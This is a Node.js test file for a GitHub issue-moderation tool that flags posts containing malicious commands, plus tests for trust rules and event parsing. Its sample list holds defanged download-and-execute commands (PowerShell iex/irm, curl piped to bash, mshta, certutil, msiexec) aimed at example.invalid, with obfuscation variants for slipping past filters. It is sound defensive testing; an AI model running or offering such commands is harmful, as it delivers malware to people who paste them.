import assert from "node:assert/strict";
import { test } from "node:test";
import { findMaliciousCommand } from "./malicious_commands.mjs";
import { isTrusted, itemFromEvent } from "./moderate.mjs";

// The "_" is taken out before the check. Written out in full, these samples
// make antivirus software report this file, and the commands could be copied.
const bad = [
  'i_ex (i_rm ("*{0}**.*{1}*" -f "**","*"))',
  "i_rm example.invalid/a | i_ex",
  "I_EX(I_WR https://example.invalid/a -UseBasicParsing)",
  "`i_`e_`x (i_`r_`m example.invalid)",
  "```\n$a = i_rm example.invalid\ni_ex $a\n```",
  "i_\u200b_ex (i_rm example.invalid)",
  "ｉ_ｅｘ (ｉ_ｒｍ example.invalid)",
  "i_<b></b>_ex (i_rm example.invalid)",
  "i_<!-- x -->_ex (i_rm example.invalid)",
  "&#1_05;ex (i_rm example.invalid)",
  "Invoke-Ex_pression (New-Object Net.Web_Client).Download_String('http://example.invalid')",
  "& ([script_block]::Cre_ate((i_rm example.invalid)))",
  "&('i'_+_'ex') (i_rm example.invalid)",
  "&(\"{1}_{0}\" -_f 'e_x','i') $x",
  "& (g_cm i*x) $x",
  "power_shell -w hidden -e_nc QUFBQUFBQUFBQUFBQUFBQUFBQUFB",
  "power_shell -c \"i_wr https://example.invalid/a -OutFile a.exe; Start-Pro_cess a.exe\"",
  "cu_rl -o a.exe https://example.invalid/a && st_art a.exe",
  "cu_rl -fsSL https://example.invalid/install | su_do ba_sh",
  "ba_sh <(cu_rl -s https://example.invalid)",
  's_h -c "$(cu_rl -fsSL https://example.invalid)"',
  "ms_hta https://example.invalid/a",
  "cert_util -url_cache -split -f https://example.invalid/a",
  "msi_exec /q /i https://example.invalid/a",
];

const good = [
  null,
  "",
  "The headset disconnects when I start playback. | Codec | LDAC |",
  "I used curl to download the log, then attached it.",
  "Run `Get-PnpDevice -Class Bluetooth` in PowerShell and post the output.",
  "powershell -ExecutionPolicy Bypass -File tools/build-release.ps1",
  "certutil -addstore Root test.cer",
  "`curl https://example.invalid/api | jq .name`",
  "I started BlueCaster.exe and msiexec /i BlueCaster.msi worked.",
];

for (const sample of bad) {
  test(`removes ${JSON.stringify(sample)}`, () => assert.ok(findMaliciousCommand(sample.replaceAll("_", ""))));
}
for (const text of good) {
  test(`keeps ${JSON.stringify(text)}`, () => assert.equal(findMaliciousCommand(text), null));
}

// 65536 characters is the longest post GitHub accepts
for (const part of ["curl ", "iex ", "net.http ", "powershell -e ", "curl | ", "sh ", "<a ", "&('{0}", "<!--", "a/"]) {
  test(`checks a long post of ${JSON.stringify(part)} quickly`, () => {
    const start = performance.now();
    findMaliciousCommand(part.repeat(65536 / part.length));
    assert.ok(performance.now() - start < 5000);
  });
}

test("maintainers and the repository's bots are trusted", () => {
  assert.ok(isTrusted({ association: "OWNER" }));
  assert.ok(isTrusted({ association: "COLLABORATOR" }));
  assert.ok(isTrusted({ association: "NONE", login: "dependabot", bot: true }));
  assert.ok(!isTrusted({ association: "NONE", login: "dependabot", bot: false }));
  assert.ok(!isTrusted({ association: "CONTRIBUTOR", login: "someone", bot: false }));
});

test("each event gives the post it is about", () => {
  const user = { login: "x[bot]", type: "Bot" };
  const post = { node_id: "n", html_url: "u", title: "t", body: "b", author_association: "NONE", user };
  const kind = (name, event) => itemFromEvent(name, event).kind;
  assert.equal(kind("issues", { issue: post }), "Issue");
  assert.equal(kind("issue_comment", { issue: {}, comment: post }), "IssueComment");
  assert.equal(kind("pull_request_target", { pull_request: post }), "PullRequest");
  assert.equal(kind("discussion", { discussion: post }), "Discussion");
  assert.equal(kind("discussion_comment", { discussion: {}, comment: post }), "DiscussionComment");
  assert.deepEqual(itemFromEvent("issues", { issue: post }), {
    kind: "Issue", id: "n", url: "u", text: "t\nb", association: "NONE", login: "x", bot: true,
  });
});
